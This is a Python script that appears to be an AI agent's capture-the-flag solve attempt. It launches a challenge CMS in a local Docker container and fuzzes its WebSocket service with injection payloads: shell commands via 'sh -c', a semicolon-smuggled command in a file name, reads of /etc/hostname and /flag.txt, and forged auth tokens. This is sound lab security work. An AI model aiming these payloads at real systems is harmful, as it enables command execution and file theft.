#!/usr/bin/env python3
from __future__ import annotations

import base64
import contextlib
import hashlib
import json
import os
from pathlib import Path
import shutil
import signal
import socket
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "hidden_ws_type_probe"
RUNTIME = OUT / "runtime"
SOCK = OUT / "sock" / "whws.sock"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = f"whcms-codex09-hidden-ws-{os.getpid()}"
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"
NONCE = f"HID09_{os.getpid()}_{int(time.time())}"

DEFAULT_SNIPPETS = [
    '"type":"ready"',
    '"message":"unknowntype"',
    '"message":"authrequired"',
    '"message":"notallowed"',
    '"type":"auth","ok":false',
]


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def run(cmd, **kwargs):
    return subprocess.run(
        cmd,
        text=True,
        encoding="utf-8",
        errors="replace",
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=docker_env(),
        **kwargs,
    )


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def chmod_tree(root: Path) -> None:
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run", "sock"]:
        (RUNTIME / sub if sub != "sock" else OUT / "sock").mkdir(parents=True, exist_ok=True)
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / rel, dst)
    (RUNTIME / "uploads" / "whale" / "plain.png").mkdir(parents=True, exist_ok=True)
    (RUNTIME / "uploads" / "whale" / "plain.png" / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    chmod_tree(OUT)


def start_stack(port: int) -> subprocess.Popen[bytes]:
    run(["docker", "rm", "-f", NAME])
    sh = f"""
set -euo pipefail
cp /work/{INNER.relative_to(CHAL)} /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/{SOCK.relative_to(CHAL)}
export UPLOAD_DIR=/app/uploads
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export WS_SOCKET_PATH=/work/{SOCK.relative_to(CHAL)}
gosu whcms /app/bin/whcms-signer > /work/{(OUT / "signer.stdout").relative_to(CHAL)} 2> /work/{(OUT / "signer.stderr").relative_to(CHAL)} &
gosu whcms /tmp/whws_inner > /work/{(OUT / "inner.stdout").relative_to(CHAL)} 2> /work/{(OUT / "inner.stderr").relative_to(CHAL)} &
gosu whcms /app/bin/whcms-web > /work/{(OUT / "web.stdout").relative_to(CHAL)} 2> /work/{(OUT / "web.stderr").relative_to(CHAL)} &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )
    deadline = time.time() + 30
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited rc={proc.returncode}")
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.3) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        time.sleep(0.25)
    raise RuntimeError("stack not ready")


def ws_key(label: str) -> str:
    return base64.b64encode(hashlib.sha1(label.encode()).digest()[:16]).decode()


def frame_text(msg: str, mask: bytes = b"H9tP") -> bytes:
    data = msg.encode()
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    else:
        hdr = bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))


def recv_until_idle(sock: socket.socket, idle=0.08, total=0.55) -> bytes:
    chunks = []
    end = time.time() + total
    quiet = time.time() + idle
    while time.time() < end and time.time() < quiet:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            continue
        if not chunk:
            break
        chunks.append(chunk)
        quiet = time.time() + idle
    return b"".join(chunks)


def decode_ws(buf: bytes):
    rows = []
    i = 0
    while i + 2 <= len(buf):
        b1, b2 = buf[i], buf[i + 1]
        i += 2
        n = b2 & 0x7F
        masked = bool(b2 & 0x80)
        if n == 126:
            if i + 2 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 2], "big")
            i += 2
        elif n == 127:
            if i + 8 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 8], "big")
            i += 8
        mask = b""
        if masked:
            if i + 4 > len(buf):
                break
            mask = buf[i : i + 4]
            i += 4
        if i + n > len(buf):
            break
        payload = buf[i : i + n]
        i += n
        if mask:
            payload = bytes(b ^ mask[j % 4] for j, b in enumerate(payload))
        rows.append({"opcode": b1 & 0xF, "payload": payload.decode("utf-8", "replace")})
    return rows


def web_one(port: int, label: str, frame: str) -> dict:
    req = (
        f"GET /ws HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {ws_key(label)}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    ).encode()
    row = {"kind": "web", "label": label, "sent": frame}
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
            s.settimeout(0.2)
            s.sendall(req)
            raw = recv_until_idle(s)
            head, _, rest = raw.partition(b"\r\n\r\n")
            row["status"] = head.split(b"\r\n", 1)[0].decode("utf-8", "replace") if head else ""
            if b"101" in head:
                s.sendall(frame_text(frame))
                rest += recv_until_idle(s)
                row["frames"] = decode_ws(rest)
            else:
                row["body_prefix"] = rest[:300].decode("utf-8", "replace")
    except Exception as exc:
        row["error"] = repr(exc)
    return row


def direct_one(label: str, frame: str) -> dict:
    row = {"kind": "direct", "label": label, "sent": frame}
    req = (
        "GET /ws HTTP/1.1\r\n"
        "Host: whcms.local\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {ws_key(label)}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    ).encode()
    try:
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
            s.settimeout(1.0)
            cwd = os.getcwd()
            try:
                os.chdir(SOCK.parent)
                s.connect(SOCK.name)
            finally:
                os.chdir(cwd)
            s.sendall(req)
            raw = recv_until_idle(s)
            head, _, rest = raw.partition(b"\r\n\r\n")
            row["status"] = head.split(b"\r\n", 1)[0].decode("utf-8", "replace") if head else ""
            s.sendall(frame_text(frame))
            rest += recv_until_idle(s)
            row["frames"] = decode_ws(rest)
    except Exception as exc:
        row["error"] = repr(exc)
    return row


def upload_tree():
    base = RUNTIME / "uploads"
    if not base.exists():
        return []
    return sorted(str(p.relative_to(base)) for p in base.rglob("*"))


def payload_templates() -> list[dict]:
    command = f"printf {NONCE}_CMD>/app/uploads/{NONCE}_cmd"
    long_text = f"{NONCE}-" + ("A" * 64)
    types = [
        "deb",
        "debug",
        "dump",
        "vm",
        "vm2",
        "shell",
        "aiwire",
        "shape",
        "guard",
        "trace",
        "snapshot",
        "read",
        "file",
        "open",
        "status",
        "info",
        "version",
        "ping",
        "echo",
    ]
    rows = []
    for typ in types:
        rows.append({"type": typ})
        rows.append({"type": typ, "text": long_text, "message": long_text, "data": long_text})
        rows.append({"type": typ, "path": "/etc/hostname", "file": "/etc/hostname", "name": "/etc/hostname"})
        rows.append({"type": typ, "path": "/flag.txt", "file": "/flag.txt", "name": "/flag.txt"})
        rows.append({"type": typ, "cmd": command, "command": command, "argv": ["sh", "-c", command]})
    rows.extend(
        [
            {"type": "message", "text": long_text},
            {"type": "process", "name": f"{NONCE};printf {NONCE}_PROC>/app/uploads/{NONCE}_proc;.png"},
            {"type": "auth", "token": ""},
            {"type": "auth", "token": f"v1|username=|role=|exp=0|{NONCE}"},
        ]
    )
    return rows


def interesting_payloads(row: dict) -> list[str]:
    payloads: list[str] = []
    for frame in row.get("frames", []):
        payloads.append(frame.get("payload", ""))
    for event in row.get("events", []):
        if event.get("kind") == "recv":
            payloads.append(event.get("value", ""))
    return payloads


def is_interesting(row: dict) -> bool:
    payloads = interesting_payloads(row)
    joined = "\n".join(payloads)
    if NONCE in joined:
        return True
    if row.get("error") or row.get("returncode", 0) not in (0, None):
        return True
    for p in payloads:
        compact = p.replace(" ", "")
        if not any(snippet in compact for snippet in DEFAULT_SNIPPETS):
            return True
    return False


def main() -> int:
    reset_runtime()
    port = free_port()
    report = {"nonce": NONCE, "port": port, "before_tree": upload_tree(), "cases": []}
    proc = None
    try:
        proc = start_stack(port)
        templates = payload_templates()
        partial = OUT / "partial_cases.jsonl"
        partial.write_text("")
        for idx, obj in enumerate(templates):
            frame = json.dumps(obj, separators=(",", ":"))
            label = f"case_{idx:03d}_{str(obj.get('type', 'none'))[:18].replace('/', '_')}"
            for row in (web_one(port, "web_" + label, frame), direct_one("direct_" + label, frame)):
                report["cases"].append(row)
                with partial.open("a") as fh:
                    fh.write(json.dumps(row) + "\n")
        time.sleep(0.5)
        report["after_tree"] = upload_tree()
        report["created_markers"] = [p for p in report["after_tree"] if NONCE in p]
        for name in ["inner.stdout", "inner.stderr", "web.stdout", "web.stderr", "signer.stdout", "signer.stderr"]:
            p = OUT / name
            report[name] = p.read_text(errors="replace")[-4000:] if p.exists() else ""
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
    interesting = []
    response_classes: dict[str, int] = {}
    for row in report["cases"]:
        payloads = interesting_payloads(row)
        key = "|".join(payloads) or row.get("status", "") or row.get("stderr", "")[:80] or "no-output"
        response_classes[key] = response_classes.get(key, 0) + 1
        if is_interesting(row):
            interesting.append(
                {
                    "label": row.get("label"),
                    "sent": row.get("sent"),
                    "payloads": payloads,
                    "error": row.get("error"),
                    "returncode": row.get("returncode"),
                    "stderr": row.get("stderr", "")[:500],
                }
            )
    summary = {
        "nonce": NONCE,
        "case_count": len(report["cases"]),
        "interesting_count": len(interesting),
        "interesting": interesting[:80],
        "created_markers": report.get("created_markers", []),
        "response_classes": response_classes,
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
